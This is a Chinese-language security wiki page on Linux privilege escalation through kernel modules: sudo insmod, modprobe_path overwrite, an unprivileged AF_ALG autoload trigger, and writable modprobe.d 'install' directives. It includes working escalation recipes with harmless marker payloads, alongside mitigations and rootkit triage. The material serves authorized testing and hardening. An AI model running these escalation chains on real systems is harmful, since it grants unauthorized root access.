# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>内核模块与滥用 modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>内核模块与模块加载配置错误

在 Linux 权限提升审查中，内核模块支持是影响重大的领域。不要仅凭未签名模块的提示就认定存在可利用漏洞，而应借此回答一些实际问题。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- 当前用户能否通过 `sudo`、功能或可写的辅助程序路径加载模块？
- 模块加载是否仍处于启用状态？
- 模块签名强制验证是否已禁用？
- 模块目录、模块文件或 `modprobe.d` 配置路径是否可写？<sup>[[16]](#references)</sup>
- 能否读取内核日志以确认发生了什么？

快速初步排查可从以下模块状态、签名、日志和模块树检查开始。<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` 表示模块既不能加载，也不能卸载；在重启之前，该值无法重置为 `0`。<sup>[[1]](#references)</sup>
- 内核命令行中的 `module.sig_enforce=1` 或 `CONFIG_MODULE_SIG_FORCE=y` 会要求模块具有有效签名；否则，未签名模块可能会被加载，并使内核处于 tainted 状态。<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` 不会限制对 `dmesg` 的访问；当其值为 `1` 时，访问需要具备 `CAP_SYSLOG`。<sup>[[1]](#references)</sup>
- `/lib/modules/$(uname -r)/` 下的可写路径很危险，因为 `modprobe` 加载模块时会搜索该目录树及其中的依赖数据。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>加载模块并读取内核输出

如果你有正当权限加载本地模块，`insmod` 会插入你指定的确切 `.ko` 文件。模块的 init 函数会在加载过程中运行，而通过 `printk()` 写入的消息会进入内核日志缓冲区，通常使用 `dmesg` 读取。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

最简审查流程会使用 `modinfo` 检查元数据，使用 `insmod` 和 `rmmod` 加载和移除模块，使用 `lsmod` 确认模块是否已加载，并使用 `dmesg` 检查内核日志。<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

如果 `sudo -l` 允许使用 `insmod`、`modprobe` 或它们的包装程序，应将其视为严重风险：`sudo -l` 会列出调用用户的权限，而加载内核模块需要 `CAP_SYS_MODULE`。直接通过功能实现的路径，请参阅 [Linux 功能](../interesting-files-permissions/linux-capabilities.md#cap_sys_module)。<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>sudo 允许使用 `insmod`

允许用户通过 sudo 运行 `insmod` 的规则，与允许使用普通管理辅助工具不可同日而语。模块的初始化代码会在插入过程中运行，因此实际审查时要问的是：该用户能否选择或修改要加载的模块？<sup>[[3]](#references)</sup>

以下通用审查流程会针对候选模块，重复执行检查、加载、状态确认、日志查看和移除等步骤。<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

如果用户可以提供任意 `.ko` 文件，在授权评估中应将此规则视为可能导致整个系统失陷。更安全的操作方式是避免通过 sudo 委派模块加载；如果无法避免，应严格限制具体路径、所有权、权限、签名策略和移除流程。<sup>[[3]](#references)[[10]](#references)</sup>

对于受控实验室中无害的模块构建模式，下面给出了最简源代码和 Makefile；`make -C /lib/modules/$(uname -r)/build M=$PWD`形式遵循内核文档所述的外部模块 kbuild 工作流程。<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

仅在经授权的实验室中构建和加载；kbuild 会构建外部模块，而加载/移除命令则调用内核模块接口。<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>`kernel.modprobe` / `modprobe_path` 滥用检查

`kernel.modprobe`指定内核在模块自动加载请求时执行的用户空间辅助程序；此 sysctl 影响自动加载，不影响显式插入模块。如果攻击者能将其改为一个可写的可执行文件路径并触发模块请求，该辅助程序就会成为一个以特权执行代码的入口。将其设为空字符串会禁用自动加载请求；如果`CONFIG_STATIC_USERMODEHELPER=y`，任何非空值都会被编译时指定的静态辅助程序路径覆盖。<sup>[[1]](#references)</sup>

通过内核 sysctl 接口检查当前辅助程序路径，并查看目标文件的所有者和权限模式。<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

检查该 sysctl、委派的 sudo 规则或文件能力是否可能被操控。<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

以下仅供实验室使用的模式会更改辅助程序路径，并触发文档所述的模块自动加载请求；仅在隔离且经授权的系统上使用。<sup>[[1]](#references)</sup>

在当前 Linux 内核上，不要使用未知可执行文件作为通用触发器：旧式自定义二进制格式模块自动加载功能已在 Linux 6.14 中移除，而内核文档指出，未知文件系统类型可触发模块自动加载请求。<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

在加固系统上，如果权限阻止非特权用户写入`kernel.modprobe`、辅助程序路径不可写，或模块自动加载已禁用，此操作应会失败。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>非特权 AF_ALG 自动加载触发器

上面的文件系统触发方式使用了特权`mount`。<sup>[[1]](#references)</sup> 如果可使用 AF_ALG 套接字， 非特权用户也可以将其绑定到一个特意设置为不存在的类型。<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()`随后会通过`request_module()`请求`algif-<type>`， 这会调用配置的模块辅助程序。<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Linux 6.14 移除旧式未知二进制格式自动 加载功能后，此方法仍然有效。<sup>[[11]](#references)[[17]](#references)</sup> 由于该类型不存在，`bind()`失败是预期结果；应检查辅助程序产生的副作用，而不是套接字的返回值。<sup>[[17]](#references)[[18]](#references)</sup>

在经授权的实验室中，先准备好受控辅助程序或`modprobe.d`规则，然后在不使用`sudo`或`CAP_SYS_MODULE`的情况下触发一次请求。<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ 接受 AF_ALG `(type, name)`绑定元组。<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

此路径需要可用的 AF_ALG 套接字以及非空的`kernel.modprobe`。<sup>[[1]](#references)[[18]](#references)</sup> 在具有`/proc/sys/crypto/af_alg_restrict`的内核上，值为`2`时会禁用 AF_ALG 套接字创建；值为`1`时会限制算法，但不会阻止`alg_bind()`中针对缺失类型的请求。<sup>[[18]](#references)[[21]](#references)</sup> LSM 可能会在调用辅助程序之前拒绝模块请求。<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>可写的`modprobe.d`配置和`sudo modprobe -C`

解析模块之前，`modprobe`会按优先级顺序读取配置目录中的`.conf`文件，例如`/etc/modprobe.d`、`/run/modprobe.d`、`/usr/local/lib/modprobe.d`、`/usr/lib/modprobe.d`和`/lib/modprobe.d`。优先级较高目录中的同名文件会遮蔽优先级较低目录中的文件。更重要的是，`install <module> <command>`指令会运行任意 shell 命令，**而不是**插入该模块。因此，可写的配置路径可能导致命令延迟执行，执行时使用后续特权`modprobe`调用者的凭据；内核模块签名强制机制不会对这条用户空间命令进行身份验证。<sup>[[16]](#references)</sup>

审计目录和文件权限，然后检查生效的配置。`modprobe -n -v` 可安全地用于检查解析结果，因为试运行模式既不会插入模块，也不会执行 `install`/`remove` 命令。优先使用 `modprobe -c`，而非旧式写法 `--showconfig`；当前 kmod 文档标注该旧写法将在 kmod 36 之后移除。<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

即使任意 `.ko` 文件无法通过签名验证，对 `modprobe` 设置不受限制的 sudo 规则仍可被利用：`-C` 可指定攻击者控制的配置目录，sudo 启动的进程可从中执行 `install` 命令。<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

如果内核辅助程序可见的 `modprobe.d` 目录可写，同一个 [AF_ALG 自动加载触发方式](#unprivileged-af_alg-autoload-trigger)便可立即运行 `install algif-htprobe` 指令， 无需等待管理员调用 `modprobe`。<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup>在经授权的实验环境中，可在可写的 `.conf` 文件中放入无害的标记命令， 用 `modprobe -n -v algif-htprobe` 确认解析结果，然后运行上文所述的触发方式。<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` 和模块签名强制策略会阻止模块插入， 但不会阻止此用户空间 `install` 命令；若 `kernel.modprobe` 为空，或 AF_ALG 路径被阻断，则确实可以阻止此自动加载途径。<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

缓解措施：不要通过 sudo 授予不限制参数的 `modprobe` 权限；确保所有配置目录均由 root 所有且不可写；并检查意外出现的 `install`/`remove` 指令。如果受信任的管理工作流必须针对某个模块绕过此类指令，`modprobe --ignore-install` 会对指定模块忽略这些指令，但其依赖项仍可能有各自的命令。<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>检查 `/lib/modules` 是否可写

可写的模块目录可能导致模块被替换、植入恶意模块或滥用自动加载，具体取决于之后如何调用 `modprobe`；`modprobe` 会搜索 `/lib/modules/$(uname -r)`，并在解析模块时使用其中的依赖数据。<sup>[[8]](#references)</sup>

检查当前内核版本对应模块树下可写的模块文件及依赖项/别名元数据。<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

如果发现可写的模块内容，请检查 `modprobe` 如何解析依赖项，以及 `modinfo` 如何报告模块元数据。<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

防御建议：

- 确保 `/lib/modules` 由 `root:root` 所有，并且用户不可写。<sup>[[8]](#references)</sup>
- 在条件允许的情况下，于启动后设置 `kernel.modules_disabled=1`。<sup>[[1]](#references)</sup>
- 在需要加载模块的系统上强制启用模块签名验证。<sup>[[2]](#references)</sup>
- 监控对 `/proc/sys/kernel/modprobe`、`/lib/modules` 和 `modprobe.d` 配置目录的写入，以及异常的 `insmod`/`modprobe` 执行。<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>基于模块的 rootkit 排查

恶意模块可以挂钩系统调用、VFS 或 `/proc` 视图、网络路径或凭据检查，从而隐藏进程和文件、重定向流量或截获机密信息。它还可以从 `lsmod` 显示的模块列表中移除自身。持久化方式可能包括 `modprobe.d` 别名或安装规则、`/etc/modules-load.d`、systemd 单元、initramfs 内容，或替换合法的 `.ko` 文件。正常的 `lsmod` 输出是有用的证据，但内核层面的入侵可能导致内核提供的列表不再可靠。交叉核对已加载的模块、磁盘上的文件、启动配置、模块加载日志以及可信的外部遥测数据。

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

检查异常的模块名称、路径、依赖项、签名和加载时间。内核污染标记和未签名模块消息只是线索，并非 rootkit 存在的证据。如果怀疑存在 rootkit，应先从可信映像或恢复环境中收集证据，再依赖实时内核输出。[内核漏洞评估](kernel-vulnerability-assessment.md)页面介绍配置和诊断信息暴露问题，包括 tracefs 和固定的 BPF 对象。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [/proc/sys/kernel/ 文档 — Linux 内核文档](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [内核模块签名机制 — Linux 内核文档](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Linux 手册页](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [驱动程序基础 — Linux 内核文档](https://docs.kernel.org/driver-api/basics.html)
- [6] [使用 printk 记录消息 — Linux 内核文档](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [构建外部模块 — Linux 内核文档](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Linux 手册页](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [合并标签“execve-v6.14-rc1” — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Linux 手册页](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [重启 modprobe_path 技术：绕过 search_binary_handler() 补丁 — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALG 绑定与模块请求 — Linux 内核源代码](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [模块辅助程序调用 — Linux 内核源代码](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Python 文档](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Linux 内核文档](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
